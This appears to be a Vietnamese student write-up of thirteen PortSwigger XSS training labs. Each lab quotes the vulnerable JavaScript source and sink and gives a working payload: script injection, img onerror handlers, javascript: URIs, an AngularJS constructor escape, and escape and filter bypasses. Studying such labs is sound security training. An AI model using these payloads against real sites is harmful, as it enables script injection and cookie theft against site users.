# APPRENTICE
## Bài 1: Reflected XSS into HTML context with nothing encoded

![alt text](images/image-13.png)

Bài lab chứa lỗ hổng reflected XSS trong chức năng `search`, mục tiêu của ta là khai thác để gọi hàm `alert`

Test thử chức năng search ta thấy nó hiện kết quả trả về cùng với dòng chữ X search results for 'ABC' như hình dưới

![alt text](images/image-1.png)

Vậy, input của ta sẽ được trả về hoàn toàn ra giao diện cho ta. Thử với input XSS như sau:
```html
`<script>alert(1)</script>`
```
Kết quả:

![alt text](images/image-2.png)
![alt text](images/image-3.png)

## Bài 2: Stored XSS into HTML context with nothing encoded

![alt text](images/image-4.png)
Bài lab chứa lỗ hổng stored cross-site scripting trong chức năng `comment`, mục tiêu của ta là khai thác để gọi hàm `alert`

Kiểm tra chức năng `comment` ta thấy nó có các mục input như sau:
![alt text](images/image-5.png)

Để test lỗi XSS, ta sẽ dùng payload như bài trên trong tất cả các field input. (Tuy nhiên server chỉ cho phép trên mục comment và name)
```html
`<script>alert(1)</script>`
```

Kết quả:
![alt text](images/image-6.png)
Quay trở về blog, popup hiện lên:
![alt text](images/image-8.png)

## Bài 3: DOM XSS in document.write sink using source location.search

![alt text](images/image-7.png)
Bài lab chưa lỗ hổng DOM-Based XSS trong chức năng search. Khai thác và gọi hàm alert.

- Kiểm tra source code ta thấy đoạn Javascript như sau:
  
![alt text](images/image-9.png)
Đoạn code thực hiện các bước sau:
1. Lấy giá trị tham số `search` từ URL:
```html
window.location.search
```
1. Gán giá trị đó vào biến `query`
2. Nếu `query` tồn tại -> gọi hàm `trackSearch(query)`
3. Hàm `trackSearch` sẽ chèn dữ liệu vào HTML bằng:
```
document.write(...)
```
Source (nguồn dữ liệu):
```html
(new URLSearchParams(window.location.search)).get('search')
```
Sink (điểm nguy hiểm):
```
document.write(...)
```
Để khai thác lỗ hổng, ta có payload:
```
https://0ade00240400e85e8103706300bd00e0.web-security-academy.net/?search="><script>alert(1)</script>
```
trong đó:
- `"` -> đóng attribute src
- `>` -> đóng thẻ `<img>`
- `<script>` -> chèn script độc hại

-> Trình duyệt sẽ thực thi JavaScript
![alt text](images/image-10.png)
- Kết quả:
  
![alt text](images/image-11.png)

## Bài 4: DOM XSS in document.write sink using source location.search inside a select element

![alt text](images/image-14.png)
Bài lab chứa lỗ hổng DOM-Based XSS trong chức năng `stock checker` khi nó sử dụng `document.write` để ghi giá trị tham số (trên URL) vào DOM. Khai thác và gọi hàm `alert`.

Mở source của trang web lên ta thấy phần code chứa lổ hỗng như sau:
![alt text](images/image-15.png)
Nếu trên URL có `storeId` nó sẽ ghi thêm 1 thẻ `option` vào DOM, nếu không thì nó ghi theo mặc định. (Các cửa hàng London, Paris, Milan).

Source (nguồn dữ liệu):
```
(new URLSearchParams(window.location.search)).get('storeId')
```
Sink (điểm nguy hiểm):
```
document.write(...)
```
Chỉ cần thêm url 1 param `storeId` với giá trị là payload XSS escape thẻ option là ta có thể khai thác được.

Ví dụ ta thêm &storeId=test123 thì nó sẽ ghi vào DOM như sau:
![alt text](images/image-16.png)

Chèn thêm payload sau vào URL:
```
&storeId="></select><img src=1 onerror=alert(1)>
```
![alt text](images/image-17.png)
- Kết quả:

![alt text](images/image-18.png)

## Bài 5: DOM XSS in innerHTML sink using source location.search
![alt text](images/image-19.png)
Bài lab chứa lỗi hổng DOM-Based XSS trong chức năng `search`, nó dùng hàm `innerHTML` để thay đổi content của 1 thẻ div dựa theo `search query`. Khai thác và gọi hàm `alert`.

Kiểm tra source code ta thấy đoạn script:
![alt text](images/image-20.png)
Đoạn code trên thực hiện các bước sau:
1. Lấy giá trị tham số `search` từ URL thông qua
```
window.location.search
```
2. Gán giá trị này vào biến `query`
3. Nếu `query` tòn tại, gọi hàm `doSearchQuery`
4. Hàm `doSearchQuery` sẽ chèn giá trị `query` vào phần tử HTML có id là `searchMessage` bằng thuộc tính `innerHTML`

Nội dung thẻ đó như sau:
![alt text](images/image-21.png)

Nội dung input của ta sẽ đc đặt thẳng vào nội dung thẻ span này, ta có thể khai thác trực tiếp mà không cần escape.

Vì innerHTML không chấp nhận thẻ script và cũng không thực thi các sự kiện svg onload, các để exploit là dùng thẻ img hoặc iframe.
```
?search=<img src=1 onerror=alert(1)>
```
![alt text](images/image-22.png)

- Kết quả:

![alt text](images/image-23.png)

## Bài 6: DOM XSS in jQuery anchor href attribute sink using location.search source

![alt text](images/image-24.png)

Bài lab chứa lỗ hổng DOM-based XSS trong chức năng feedback, nó sử dụng hàm chọn `$` của thư viện jQuery để tìm một phần tử liên kết và thay đổi thuộc tính `href` của phần tử đó bằng dữ liệu từ `location.search`. Để giải quyết bài thực hành này, hãy đặt liên kết `back` thành `alert document.cookie`

Đoạn script xử lý của chức năng đó như sau:
```
$(function() {
    $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```
1. Lấy giá trị `returnPath` từ URL
2. Gán giá trị này vào thuộc tính `href` của thẻ có id `backLink`

Source:
```
window.location.search
```
- Dữ liệu được lấy từ query string của URL
-> Người dùng có thể kiểm soát giá trị này

Sink:
$('#backLink').attr("href", user_input)
- Hàm attr() được sử dụng để gán giá trị cho thuộc tính `href`
- Không có cơ chế kiểm tra hoặc lọc dữ liệu đầu vào

-> Ta sẽ sửa lại giá trị tham số là
```
javascript:alert(document.cookie)
```
![alt text](images/image-26.png)
Khi đó trong DOM sẽ thành:
```
<a id="backLink" href="javascript:alert(document.domain)">Back</a>
```
![alt text](images/image-25.png)

- Kết quả:
  
![alt text](images/image-27.png)

## Bài 7: DOM XSS in jQuery selector sink using a hashchange event
![alt text](images/image-28.png)

Bài lab chứa lỗ hổng DOM-based XSS trên trang `home`. Nó sử dụng hàm chọn `$()` của jQuery để tự động cuộn đến một bài viết cụ thể, tiêu đề bài viết được truyền qua thuộc tính `location.hash`. Để giải bài tập này, hãy cung cấp mã khai thác cho nạn nhân, mã này sẽ gọi hàm `print()` trong trình duyệt của họ.

Đoạn script được sử dụng để tự động cuộn (scroll) đến bài viết có tiêu đề phù hợp với giá trị trong URL fragment (location.hash):
```
$(window).on('hashchange', function(){
    var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
    if (post) post.get(0).scrollIntoView();
});
```
- Khi phần `#` trong URL thay đổi (hashchange)
- Ứng dụng sẽ lấy giá trị sau dấu `#`
- Tìm phần tử `<h2>` chứa nội dung tương ứng
- Cuộn trang đến phần tử đó

Source:
```
window.location.hash
```
- Lấy dữ liệu từ URL (sau dấu `#`)
- Người dùng có thể kiểm soát

Sink:
```
$('section.blog-list h2:contains(' + user_input + ')')
```
- Dữ liệu người dùng được chèn trực tiếp vào jQuery selector

Ý tưởng:
1. Tải trang ban đầu
```
https://lab-url/#
```
- Trang được load với hash rỗng
- Chưa có gì xảy ra
2. Kích hoạt `onload`
```
onload = "this.src += '<img src=1 onerror=print()>' "
```
- Khi `iframe` load xong
- URL được đổi thành
```
https://lab-url/#<img src=1 onerror=print()>
```
3. Trigger `hashchange`
- Khi phần # thay đổi
- `hashchange` được kích hoạt
```
$(window).on('hashchange', function(){ ... });
```
4. Dữ liệu được đưa vào jQuery selector
```
$('section.blog-list h2:contains(' + user_input + ')')
```
trong đó:
```
user_input = <img src = 1 onerror=print()>
```
5. Chèn HTML độc hại
- jQuery xử lý input như HTML
- Tạo phần tử `<img src=1 onerror=print()>`
6. Thực thi mã độc
- `src=1` -> Lỗi tải ảnh
- Sự kiện `onerror` được kích hoạt
- Gọi hàm `print()`

![alt text](images/image-30.png)

- Kết quả:
  
![alt text](images/image-31.png)

## Bài 8: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
![alt text](images/image-32.png)

Bài lab chứa lỗ hổng DOM-based XSS trong biểu thức `Angular JS` thuộc chức năng `search`. Khai thác và gọi hàm `alert`

AngularJS là một thư viện JavaScript phổ biến, quét nội dung của các thẻ HTML chứa thuộc tính `ng-app` (còn được gọi là chỉ thị AngularJS). Khi một chỉ thị được thêm vào mã HTML, bạn có thể thực thi các biểu thức JavaScript bên trong dấu ngoặc nhọn kép. Kỹ thuật này hữu ích khi dấu ngoặc nhọn được mã hóa

Khi có thuộc tính `ng-app` trong html element thì angularjs sẽ tìm các vị trí nằm trong cặp dấu `{{ }}` và thực thi JavaScript-like code trong đó

Xem source code ta chú ý, trong thẻ `body` đã có thuộc tính `ng-app`
![alt text](images/image-33.png)

Thử `{{ 1 + 2}}` ta thấy nó hiển thị ra như sau:
![alt text](images/image-34.png)

Thử lại với payload khác để kích hoạt xss, ta khởi tạo một đối tượng với hàm constructor, bên trong chứa tham số gây XSS
```
{{constructor.constructor('alert(1))()}}
```
Hàm số được truyền dưới dạng tham số sẽ được evaluate và sẽ thực thi alert()
![alt text](images/image-35.png)

Kết quả:
![alt text](images/image-36.png)

## Bài 9: Reflected DOM XSS
![alt text](images/image-37.png)
Bài lab minh họa lỗ hổng DOM reflected. Lỗ hổng này xảy ra khi `server-side application` xử lý dữ liệu từ một `request` và echo lại dữ liệu đó trong `response`. Sau đó, một đoạn mã trên trang sẽ xử lí `reflected data` theo cách không an toàn và cuối cùng ghi nó vào một đích đến nguy hiểm.

Để giải bài lab, tạo một đoạn mã tấn công gọi hàm `alert`

Đầu tiên, ta sẽ thử tìm kiếm từ khóa bất kì trên thanh `search` của trang web
![alt text](images/image-38.png)
Có thể thấy, server trả lại (reflect) input trong response dưới dạng JSON có format như sau:
```
{"results":[],"searchTerm":"youngtobi"}
```

Kiểm tra tệp `search-result.js`
```
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
Cache-Control: public, max-age=3600
X-Frame-Options: SAMEORIGIN
Content-Length: 2728

function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();

    function displaySearchResults(searchResultsObj) {
        var blogHeader = document.getElementsByClassName("blog-header")[0];
        var blogList = document.getElementsByClassName("blog-list")[0];
        var searchTerm = searchResultsObj.searchTerm
        var searchResults = searchResultsObj.results

        var h1 = document.createElement("h1");
        h1.innerText = searchResults.length + " search results for '" + searchTerm + "'";
        blogHeader.appendChild(h1);
        var hr = document.createElement("hr");
        blogHeader.appendChild(hr)

        for (var i = 0; i < searchResults.length; ++i)
        {
            var searchResult = searchResults[i];
            if (searchResult.id) {
                var blogLink = document.createElement("a");
                blogLink.setAttribute("href", "/post?postId=" + searchResult.id);

                if (searchResult.headerImage) {
                    var headerImage = document.createElement("img");
                    headerImage.setAttribute("src", "/image/" + searchResult.headerImage);
                    blogLink.appendChild(headerImage);
                }

                blogList.appendChild(blogLink);
            }

            blogList.innerHTML += "<br/>";

            if (searchResult.title) {
                var title = document.createElement("h2");
                title.innerText = searchResult.title;
                blogList.appendChild(title);
            }

            if (searchResult.summary) {
                var summary = document.createElement("p");
                summary.innerText = searchResult.summary;
                blogList.appendChild(summary);
            }

            if (searchResult.id) {
                var viewPostButton = document.createElement("a");
                viewPostButton.setAttribute("class", "button is-small");
                viewPostButton.setAttribute("href", "/post?postId=" + searchResult.id);
                viewPostButton.innerText = "View post";
            }
        }

        var linkback = document.createElement("div");
        linkback.setAttribute("class", "is-linkback");
        var backToBlog = document.createElement("a");
        backToBlog.setAttribute("href", "/");
        backToBlog.innerText = "Back to Blog";
        linkback.appendChild(backToBlog);
        blogList.appendChild(linkback);
    }
}
```
Tệp `.js` gồm 2 func chính, luồng của nó như sau:
- Khởi tạo 1 query để kiểm tra dựa theo search query
- `eval('var searchResultsObj = ' + this.responseText)`: máy chủ trả về một chuỗi dữ liệu dạng JSON. Hàm `eval()` sẽ thực thi chuỗi đó như mã JavaScript để biến nó thành một đối tượng thực tế
-> `sink`
- Gọi hàm `displaySearchResults` để hiển thị kết quả tìm kiếm.

Payload tấn công:
```
\"-alert(1)}//
```
- `\`: Dùng để phá cơ chế escape của server. Server sẽ escape dấu `"` thành `\"`, vì vậy khi ta thêm `\` phía trước, kết quả sẽ thành `\\"`

Trong Javascript:
- `\\` = `\`
- Dẫn đến dấu `"` không còn bị escape
-> Cho phép đóng chuỗi sớm

Sau khi bypass escape, dấu `"` này sẽ kết thúc chuỗi `"searchTerm"`

Ví dụ:
```
"searchTerm":"\" <- bị đóng sớm tại đây
```
- `-alert(1)` là phần thực thi mã JavaScript

Dấu `-` được dùng ddeer nối biểu thức trước và sau thành JavaScript hợp lệ -> `alert(1)` được thực thi

- `}` dùng để đóng object JSON sớm
- `//` dùng để comment phần còn lại của code

Kết quả:
```
{"results":[],"searchTerm":"\\"-alert(1)}//"}
```
![alt text](images/image-39.png)
![alt text](images/image-40.png)

## Bài 10: Stored DOM XSS
![alt text](images/image-41.png)

Bài lab minh họa lỗ hổng `stored DOM` trong chức năng `comment`. Khai thác và gọi chức năng `alert()`

```
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
Cache-Control: public, max-age=3600
X-Frame-Options: SAMEORIGIN
Content-Length: 2773

function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let avatarImgElement = document.createElement("img");
            avatarImgElement.setAttribute("class", "avatar");
            avatarImgElement.setAttribute("src", comment.avatar ? escapeHTML(comment.avatar) : "/resources/images/avatarDefault.svg");

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(avatarImgElement);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = escapeHTML(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

Sử dụng Burp Suite, kiểm tra source JavaScript của trang web, ta thấy luồng hoạt động của nó giống như bài trước, chỉ khác là giờ nó không dùng hàm `eval()` nữa mà thay vào đó là `JSON.parse()`:

Ngoài ra, có hàm `escapeHTML()`:
```
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```
Hàm này dùng đề ngăn chặn việc chèn HTML độc hại bằng cách replace `<`, `>` khiến cho trình duyệt sẽ hiển thị text thay vì chạy script.

Tuy nhiên hàm `replace` chỉ replace first element mà nó match, nên để bypass, ta chỉ cần đặt cặp dấu ngoặc nhọn phía trước payload.

```
<><img src = x onerror=alert(1)>
```

- Kết quả:
  
![alt text](images/image-42.png)
![alt text](images/image-43.png)

# Bài 11: Reflected XSS into attribute with angle brackets HTML-encoded

Bài lab chứa 1 lỗ hổng `reflected XSS` trong chức năng `search` nơi dấu ngoặc nhọn đã được mã hóa HTML. Khai thác và gọi chức năng `alert()`

Đầu tiên, ta sẽ thử tìm kiếm từ khóa bất kì trên thanh `search` của trang web, sau đó kiểm tra thử source 

![alt text](images/image-44.png)

Vì trang web đã thực hiện HTML-encode với dấu `< >` nên ta sẽ khai thác thông qua việc escape giá trị thuộc tính `value` của thẻ nơi mà input ta nhập được đưa vào.

Payload:
```
" autofocus onfocus=alert(1) x="
```
`"`: đóng attribute của thuộc tính `value`

`autofocus`: khi trang load thì phần tử tự động được focus, không cần người dùng tương tác

`onfocus=alert(1)`: khi phần tử được focus -> thực thi JavaScript

`x="`: đảm bảo cú pháp HTML hợp lệ

Kết quả:

![alt text](images/image-45.png)

![alt text](images/image-46.png)

# Bài 12: Stored XSS into anchor href attribute with double quotes HTML-encoded

![alt text](images/image-47.png)

Bài lab chứa 1 lỗ hổng `stored XSS` trong chức năng `comment`. Khai thác và gọi hàm `alert()` khi tên tác giả bình luận được nhấp vào

Đầu tiên, thử comment payload XSS ta thấy nó đã bị hmtl-encode

```
<section class="comment">
<p>
    <img src="/resources/images/avatarDefault.svg" class="avatar">                            <a id="author" href="<test4">&lt;test2</a> | 11 April 2026
</p>

<p>&lt;test1</p>

<p></p>
</section>
```

Tuy nhiên, ở trường `website` thì input của ta không bị encode và nằm trong dấu `""`
```
<a id="author" href="<test4">&lt;test2</a> | 11 April 2026
```

Thử escape, thì ta thấy dấu `"` đã bị encode
```
<a id="author" href="&quot; <test">abc</a> | 11 April 2026
```

Tuy nhiên trong thẻ `<a>` ta thấy có thuộc tính `href` và dữ liệu được chèn trực tiếp vào, vì thế có thể inject trực tiếp `javascript pseudo-protocol` vào để biến `href` thành mã JavaScript

```
javascript:alert(1)
```

Kết quả:

![alt text](images/image-48.png)

# Bài 13: Reflected XSS into a JavaScript string with angle brackets HTML encoded

![alt text](images/image-49.png)

Bài lab chứa một lỗ hổng "reflected XSS" trong chức năng theo dõi truy vấn tìm kiếm, nơi dấu ngoặc nhọn đã được mã hóa. Khai thác và gọi chức năng `alert`

Đầu tiên, thử nhập payload XSS vào ô tìm kiếm: `<test`

Kiểm tra src:
```
<section class=blog-header>
                        <h1>0 search results for '&lt;test'</h1>
                        <hr>
                    </section>
                    <section class=search>
                        <form action=/ method=GET>
                            <input type=text placeholder='Search the blog...' name=search>
                            <button type=submit class=button>Search</button>
                        </form>
                    </section>
                    <script>
                        var searchTerms = '&lt;test';
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
                    </script>
```

Ta thấy `<` đã bị html-encode. Ngoài ra, input của ta nhập được đem xử lí tại hàm này:

```
var searchTerms = '&lt;test';
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```
-> JavaScript context

Input ta nhập nằm trong `' '`, vì vậy ta cần payload để escape như sau:

```
'; alert(1) //
```

Sau khi inject:
```
var searchTerm = '';alert(1)//';
```
`var searchTerm = '';`: hợp lệ

`alert(1)`: chạy

`//`: comment phần `'` ở sau

Kết quả:

![alt text](images/image-50.png)

